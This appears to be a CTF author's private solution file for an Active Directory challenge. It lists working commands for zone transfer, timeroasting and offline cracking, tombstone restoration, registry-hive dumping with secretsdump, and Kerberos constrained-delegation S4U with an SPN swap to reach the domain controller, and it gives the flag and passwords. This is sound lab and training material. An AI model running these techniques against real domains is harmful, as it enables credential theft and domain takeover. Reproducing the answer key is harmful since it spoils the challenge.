# Timekeeper - intended solve (private)

Hard multi-stage Active Directory chain. The player starts with network access and no credentials and
reaches the flag on `C:\Users\Administrator\Desktop\flag.txt` on DC01.

Flag: `Alphactf{t1m3_1s_4_fl4t_c1rcl3_4nd_s0_1s_th1s_ch41n}`

Hosted externally (GCP), two public-facing hosts. NTLM is disabled domain-wide, so every authenticated
step is Kerberos. Reachable ports: DC01 tcp 53/88/389/445 + udp 53/88/123; SRV01 tcp 445.

## Setup

```bash
# /etc/hosts
34.53.210.187  dc01.alphabit.local dc01
34.79.126.57   srv01.alphabit.local srv01
# krb5.conf: realm ALPHABIT.LOCAL, kdc = dc01.alphabit.local
export KRB5_CONFIG=$PWD/krb5.conf
sudo ntpdate 34.53.210.187   # keep clock within a few minutes of the DC
```

## Stage 0 - Timeroast -> KIOSK-LEGACY$

The name of the kiosk computer account is not handed out; discover it over DNS (zone transfer is allowed),
then timeroast and crack it offline. (Timeroast only yields a RID; the password is deep in rockyou, so an
online spray will not reach it - offline cracking is the path.)

```bash
dig @34.53.210.187 alphabit.local AXFR          # reveals kiosk-legacy.alphabit.local
nxc smb 34.53.210.187 -M timeroast              # computer-account hashes by RID
#   save the RID whose hash cracks, then:
hashcat -m 31300 <hash> rockyou.txt             # -> sanFran49
getTGT.py -dc-ip 34.53.210.187 'alphabit.local/KIOSK-LEGACY$:sanFran49'
```

## Stage 1 - Reanimate the deleted user

KIOSK-LEGACY$ holds Reanimate-Tombstones on the domain root and GenericAll (inherited) on
`OU=Offboarding`. List tombstones (two decoys named `d.hale`; the real one has
`lastKnownParent=OU=Offboarding`), restore it by SID, then enable + reset its password.

```bash
export KRB5CCNAME="$PWD/KIOSK-LEGACY\$.ccache"
bloodyAD -k --host dc01.alphabit.local -d alphabit.local --dc-ip 34.53.210.187 \
  get search --base 'CN=Deleted Objects,DC=alphabit,DC=local' -c 1.2.840.113556.1.4.2064 \
  --filter '(sAMAccountName=d.hale)' --attr objectSid,lastKnownParent
# read the real SID (lastKnownParent OU=Offboarding) from your own listing - it differs per domain:
bloodyAD -k ... set restore <REAL_SID>
bloodyAD -k ... remove uac d.hale -f ACCOUNTDISABLE
bloodyAD -k ... set password d.hale 'Winter2026Pass!'   # do NOT put "hale"/"daniel" in it (complexity)
getTGT.py -dc-ip 34.53.210.187 'alphabit.local/d.hale:Winter2026Pass!'
```

Restoring the `CN=Users` decoy by SID fails with ACCESS_DENIED (KIOSK's rights are scoped to the OU).

## Stage 2 - Restricted Groups -> Backup Operators -> svc_wef

Read SYSVOL: GPO "Server Baseline 2026" (linked to `OU=Servers`) has a Restricted-Groups entry making
`Infra-Automation` (d.hale's group) a member of `BUILTIN\Backup Operators` on SRV01. This is invisible to
BloodHound/LDAP. Save the registry hives over Kerberos to the `Staging` share, then secretsdump locally.

```bash
export KRB5CCNAME="$PWD/d.hale.ccache"
reg.py -k -no-pass -dc-ip 34.53.210.187 -target-ip 34.79.126.57 \
  alphabit.local/d.hale@srv01.alphabit.local backup -o '\\srv01.alphabit.local\Staging'
# download SAM/SYSTEM/SECURITY from \\srv01\Staging, then:
secretsdump.py -sam SAM.save -system SYSTEM.save -security SECURITY.save LOCAL
#   -> _SC_EvtFwdAgent  svc_wef plaintext (does NOT crack with rockyou; must be read from the hive)
```

## Stage 3 - Constrained delegation + SPN swap + unprotect the target

`svc_wef` has protocol-transition delegation to `HTTP/dc01` only. `Administrator` is in Protected Users;
`kanyo` (admin on DC01 via `IT-Tier0` -> `BUILTIN\Administrators`) is protected through `T0-Accounts`.
`d.hale` has WriteMembers on `T0-Accounts`: remove `kanyo` from it, then S4U as `kanyo` and swap the
service from `HTTP/dc01` to `cifs/dc01` (WinRM on DC01 is disabled, so an HTTP ticket is useless as-is).

```bash
findDelegation.py -k -no-pass -dc-ip 34.53.210.187 -dc-host dc01.alphabit.local alphabit.local/d.hale
#   svc_wef  Constrained w/ Protocol Transition  HTTP/dc01
bloodyAD -k ... remove groupMember T0-Accounts kanyo        # as d.hale (WriteMembers)
getST.py -spn HTTP/dc01.alphabit.local -impersonate kanyo \
  -altservice cifs/dc01.alphabit.local -dc-ip 34.53.210.187 alphabit.local/svc_wef:'<svc_wef pw>'
# S4U as kanyo fails while kanyo is in T0-Accounts (KDC_ERR_BADOPTION); succeeds after removal.
export KRB5CCNAME="$PWD/kanyo@cifs_dc01.alphabit.local@ALPHABIT.LOCAL.ccache"
smbclient.py -k -no-pass -target-ip 34.53.210.187 -dc-ip 34.53.210.187 dc01.alphabit.local
#   use C$ ; get Users\Administrator\Desktop\flag.txt
```

## Smoke test / reset behaviour

- From a clean start the whole chain above returns the flag (verified end to end over the public IPs,
  pre and post the NTLM-off lockdown).
- A scheduled task on each VM resets the mutable state every ~15 min with a 30-min grace: it re-deletes
  `d.hale` (same SID, so ACEs persist), restores `kanyo` to `T0-Accounts`, empties `C:\Staging`, and
  resets the player-known passwords. A solve takes seconds on the final steps, so the grace does not
  interrupt a normal run. Multiple teams on one shared instance can collide on `d.hale`/`T0-Accounts`
  state; that is the known trade-off of the shared-instance deployment (tickets for stuck teams).

## Deployment notes

- Externally hosted on GCP (project `timekeeper-ctf-33e412`), not Konata. Public IPs are static.
  Full build/lockdown/reset scripts and author notes live with the author (outside this repo).
- Closed shortcuts (tested): SRV01 local admin hash gives only SRV01; SRV01$ gives only SRV01 (no DCSync);
  no GPP passwords; only `svc_wef` is kerberoastable and it does not crack; Bronze Bit patched; RBCD refuses
  protected `kanyo`; Shadow Credentials blocked (no ADCS). An earlier secret-leak via provisioning
  script-block logs on SRV01 was fixed (logging disabled + purged, WinRM removed from SRV01, Tier-0
  credentials rotated).
